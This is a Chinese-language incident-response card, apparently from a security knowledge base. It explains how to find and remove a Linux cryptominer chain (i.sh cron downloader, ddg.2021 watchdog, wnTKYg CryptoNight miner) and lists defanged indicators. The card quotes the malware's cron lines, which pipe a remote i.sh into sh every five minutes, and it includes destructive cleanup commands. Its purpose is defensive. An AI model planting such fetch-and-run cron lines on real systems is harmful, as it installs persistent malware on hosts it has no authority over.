---
id: defense-incident-response-linux-miner-ish-ddg-wntkyg-cron-watchdog-cleanup
title: Linux 挖矿木马三层组件应急：i.sh 经 cron 每 5 分钟拉取 → ddg.2021 守护下载 wnTKYg（CryptoNight / Stratum 443 矿工），按 清 cron → 杀守护与矿工 → 删文件 顺序清除
type: scenario
domain: defense
path: defense/incident-response
technique: linux-miner-ish-ddg-wntkyg-cron-watchdog-cleanup-order
tags:
- defense
- incident-response
- linux
- mining
- malware
- cron
- persistence
- watchdog
- triage
- cleanup
- stratum
- cryptonight
- aes-ni
- ioc
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1472
  verified_at: '2026-12-21T13:58:56+08:00'
  notes: '已对照原文与全部14图（BMP 转 JPEG，含查毒页哈希放大图）核对：i.sh 用 > 与 >> 向 /var/spool/cron/root 与 /var/spool/cron/crontabs/root 写 */5 curl/wget 拉取行并按 uname -m 下载 /2021/ddg.$(uname -m)、2020/2021 目录 ddg.i686 与 ddg.x86_64、wnTKYg 输出 Using JSON-RPC 2.0 / 3 miner threads / cryptonight / stratum+tcp://xmr[.]crypto-pool[.]fr:443 / Pool set diff to 50000.2、无 AES-NI 报错退出、/tmp 下 ddg.2020/ddg.2021/i.sh/wnTKYg、top -c（wnTKYg 299.8% CPU、ddg.2021 0.8%）、netstat ESTAB 外联、crontab -l 两条、md5sum d3b1700a413924743caab1460129396b、16/59 引擎、ELF 64-bit x86-64 statically linked stripped 1.3MB、SHA-1 24d3012a8dee6b1f597dc13fa6bb8cf0834679b1、SHA-256 第 5 位被箭头遮挡、处置顺序 清 cron→杀 ddg.2021/wnTKYg/curl→删 /tmp 三文件 均与原文一致。修正两处：原卡称 /tmp/wnTKYg 与 /tmp/ddg.2021 各约 300% CPU，实测截图 ddg.2021 约 0.8%，已改；按审核要求矿池域名与三个外联 IP 已去活为 [.] 写法（未原样入卡），同步 staging 草稿 md；样本名保留；卡内无作者/平台/厂商名（grep 确认）。dedup 核对：summary related 9/new 11（kswapd0 0.9234、httpdns 0.9285、dotidea 0.9056 等非同链），dedup_review 成立。原文无 CVE/受影响版本，cve: [] 正确。未实机复现。'
url: /docs/defense/incident-response/defense-incident-response-linux-miner-ish-ddg-wntkyg-cron-watchdog-cleanup/
draft: false
kb_aliases:
- wnTKYg 挖矿木马
- ddg.2021 挖矿守护进程
- i.sh 挖矿下载脚本
- cron 双路径写入 /var/spool/cron/root 与 crontabs
- CryptoNight Stratum 443 挖矿木马
- 挖矿木马 守护进程 复活
- Linux 挖矿木马 三层 排查 清除
---

## 一句话结论

Linux 主机被挖矿木马入侵后，可按「top -c 看高 CPU 进程完整路径 → netstat -pantul | grep ESTAB 看外联 → crontab 与 /var/spool/cron 查计划任务 → md5 哈希到在线多引擎平台比对」定位 i.sh（cron 下载脚本）、ddg.2021（守护/下载器）、wnTKYg（CryptoNight 矿工，Stratum over 443）三层组件，再按「清 cron → 杀 ddg.2021 与 wnTKYg → 删 /tmp 落地文件」的顺序处置；顺序颠倒会被每 5 分钟的 cron 或守护进程重新拉起。

## 原理

- **三层结构与复活链**：i.sh 是 shell 脚本，先把 `*/5 * * * * curl -fsSL http://<下载源>/i.sh | sh` 与 `wget -q -O- ... | sh` 两条计划任务用 `>`/`>>` 写入 `/var/spool/cron/root`，再 `mkdir -p /var/spool/cron/crontabs` 后同样写一份到 `/var/spool/cron/crontabs/root`（覆盖两个发行版的用户 crontab 路径，且 `>` 会覆盖掉 root 原有 crontab）；随后若 `/tmp/ddg.2021` 不存在，按 `uname -m` 用 curl（失败换 wget）下载 `<源>/2021/ddg.$(uname -m)` 到 /tmp，`chmod +x` 后执行。ddg.2021 会下载并拉起 wnTKYg，同时充当 wnTKYg 的守护进程——只删 wnTKYg 而没杀 ddg.2021，wnTKYg 很快复活；只删文件不清 cron，5 分钟后 i.sh 会重新写回 cron 并重新下载 ddg。
- **ddg 的分架构与版本目录**：下载源按年份分目录（2020/、2021/），每个目录下有 `ddg.i686` 与 `ddg.x86_64` 两个架构版本，由 `uname -m` 决定取哪个；原文观察到版本更新频繁（远不止两个版本），i.sh 中写死 `/2021/` 目录。
- **wnTKYg 是 CryptoNight 矿工**：直接运行会打印 `Using JSON-RPC 2.0`、`3 miner threads started, using 'cryptonight' algorithm.`、`Starting Stratum on stratum+tcp://xmr[.]crypto-pool[.]fr:443`、`Pool set diff to 50000.2`、`Stratum detected new block` 等日志；矿池连接走 443 端口（与 HTTPS 混在一起，按端口难区分）。文章标题虽称“比特币挖矿”，样本实际是 CryptoNight 算法（门罗币风格）矿工，矿池域名为 xmr.* 开头。运行后 `top -c` 中可见 /tmp/wnTKYg 约 299.8% CPU（多线程），/tmp/ddg.2021 约 0.8%（守护进程本身几乎不占 CPU）。
- **CPU 的 AES-NI 硬依赖**：wnTKYg 启动时检测 AES-NI，不支持则打印 `CPU does not have AES-NI, which is required.` 后退出（原文在个人 PC 上复现时即如此，`cat /proc/cpuinfo | grep aes` 确认后换到支持 AES-NI 的环境才跑起来）。CryptoNight 依赖硬件 AES 指令，因此无 AES-NI 的老 CPU 上矿工可能没跑起来，但 cron 与 ddg.2021 仍可能存在。
- **为什么处置要按顺序**：清 cron 是为了掐断“每 5 分钟一轮”的重新投递；杀 ddg.2021 是为了掐断对 wnTKYg 的守护；杀 curl 是为了掐断正在进行的下载（原文 netstat 中可见 curl 对下载源的 ESTAB 连接）；最后删 /tmp 下三个文件。若先删文件再杀进程/清 cron，文件会被重新下载。

## 触发条件

- Linux 主机（root 的 crontab 可写）被植入了 i.sh 或对应 cron 行；原文未展开初始入侵入口（作者明确说入侵根源“不做展开”），只给样本分析与处置流程。
- 主机 CPU 支持 AES-NI（wnTKYg 的要求）；否则运行即报错退出。
- 排查需要 root 权限：可查看进程、/proc、/var/spool/cron 与网络连接。
- 主机能主动访问外网（挖矿与下载都需要）。

## 利用步骤

（此处“利用步骤”为排查与处置步骤，按原文顺序整理。）

1. **进程排查（定位落地路径）**：`top -c` 看 COMMAND 列完整路径（/tmp/wnTKYg 约 299.8% CPU、/tmp/ddg.2021 约 0.8%）；`ps -ef | grep wnTKYg`、`ps -ef | grep ddg.2021`；`find / -name wnTKYg*` 找到 `/tmp/wnTKYg`。
2. **外联排查**：`netstat -pantul | grep ESTAB`，把 ESTABLISHED 连接对应到进程名：wnTKYg → 矿池 IP:443；ddg.2021 → 下载源 IP:8443；curl → i.sh 源 IP:8443。
3. **计划任务排查**：`crontab -l` 可见 `*/5 * * * * curl -fsSL http://<源>/i.sh | sh` 与 wget 版两条；再直接看 `cat /var/spool/cron/root` 与 `cat /var/spool/cron/crontabs/root`（样本两处都写）。
4. **样本确认**：`md5sum wnTKYg` 后到在线多引擎查毒平台比对；原文样本 MD5 为 d3b1700a413924743caab1460129396b（ELF 64-bit LSB executable, x86-64, statically linked, stripped，1.3MB；SHA-1 24d3012a8dee6b1f597dc13fa6bb8cf0834679b1；截图中的 SHA-256 前 4 位为 0b3c…，第 5 位被红箭头遮挡无法确认）。
5. **清 cron**：`crontab -r`（先确认没有业务计划任务）或 `vi /var/spool/cron/root`、`vi /var/spool/cron/crontabs/root` 手工删除恶意行。
6. **杀进程**：`pkill wnTKYg; pkill ddg.2021; pkill curl`；`pkill` 不好使时用 `ps -ef | grep <name>` 找 PID 再 `kill -9 PID`。
7. **删文件**：`rm -rf /tmp/wnTKYg /tmp/ddg.2021 /tmp/i.sh`。
8. **断网止血（可选）**：用 iptables OUTPUT DROP 阻断已确认的恶意外联 IP（见关联卡）。
9. **溯源**：查日志找入口、对应用与主机自查扫描、修漏洞并重建。

## PoC

```bash
# 1) 定位
top -c
ps -ef | grep wnTKYg
ps -ef | grep ddg.2021
find / -name wnTKYg*
netstat -pantul | grep ESTAB

# 2) 计划任务
crontab -l
cat /var/spool/cron/root
cat /var/spool/cron/crontabs/root

# 3) 样本确认
md5sum wnTKYg   # d3b1700a413924743caab1460129396b

# 4) 处置（顺序：清 cron → 杀进程 → 删文件）
crontab -r
pkill wnTKYg
pkill ddg.2021
pkill curl
rm -rf /tmp/wnTKYg /tmp/ddg.2021 /tmp/i.sh
```

```text
# 原文样本 ESTABLISHED 外联示例（进程 -> 目的；IP 已去活，按 [.] 还原）
wnTKYg    -> 163.172.226[.]120:443    # 矿池
ddg.2021  -> 104.131.231[.]181:8443   # 下载源
curl      -> 218.248.40[.]228:8443    # i.sh 源

# wnTKYg 启动日志特征
Using JSON-RPC 2.0
3 miner threads started, using 'cryptonight' algorithm.
Starting Stratum on stratum+tcp://xmr[.]crypto-pool[.]fr:443
Stratum detected new block
# 无 AES-NI 时：CPU does not have AES-NI, which is required.
```

## 变体与关联

- 变体/细节：cron 写入先 `>` 再 `>>`，会覆盖 root 原有计划任务，处置后需提醒业务方重建。
- 变体：ddg 版本目录随年份变化（2020/、2021/），且分 ddg.i686 / ddg.x86_64；i.sh 中写死 `/2021/` 目录。
- 变体：无 AES-NI 的主机上 wnTKYg 直接退出，只能看到 cron、i.sh 与 ddg.2021 残留；`cat /proc/cpuinfo | grep aes` 可用于快速判断。
- 关联卡片：[[defense-incident-response-linux-httpdns-miner-readdir-rootkit-ttps]]（多 cron 冗余 + 矿工下载链）、[[defense-incident-response-linux-miner-kswapd0-configrc-perl-authorized-keys]]（.configrc 脚本组，其竞品查杀脚本会把 ddg、wnTKYg 列入清理名单）、[[defense-incident-response-rocke-miner-git-hfs-cron-bashf-bashg-termhost-ttps]]、[[defense-incident-response-linux-web-intrusion-triage-checklist]]；断网阻断见 [[defense-incident-response-linux-miner-iptables-output-drop-egress-block]]。
- 关联家族：同类挖矿木马（如 .configrc/kswapd0 样本）的竞品查杀脚本列举 ddg、wnTKYg 进程名，说明该家族是当时常见的挖矿木马之一。

## 检测与防御

- **检测特征**：路径在 /tmp 的非系统进程高 CPU（约 300%，如 /tmp/wnTKYg；守护进程 /tmp/ddg.2021 几乎不占 CPU）；`ps` 中同时出现 `ddg.20xx` 与 `wnTKYg`；`netstat -pantul` 中进程对 443/8443 的 ESTABLISHED 外联；cron 中出现 `*/5 * * * * curl -fsSL ... | sh` 或 `wget -q -O- ... | sh`；`/var/spool/cron/root` 与 `/var/spool/cron/crontabs/root` 被同时写入；样本 MD5/SHA-256 命中。
- **检测（日志/行为）**：Stratum/CryptoNight 特征（`stratum+tcp://…:443`）；`CPU does not have AES-NI` 启动报错；/tmp 下新出现的 ELF。
- **防御**：限制 root crontab 写权限并审计 /var/spool/cron 变更（auditd/inotify）；/tmp 挂 noexec；出站白名单或出口代理（矿工必须主动外联，见 iptables OUTPUT 卡）；监控高 CPU 进程与 443 出站。
- **处置要点**：先清 cron（两处路径都要清），再杀 ddg.2021 与 wnTKYg，最后删文件；处理后复扫 cron 与 /tmp 确认未复活；同时追查入口（原文强调回到日志、应用与主机漏洞溯源并修补重建）。
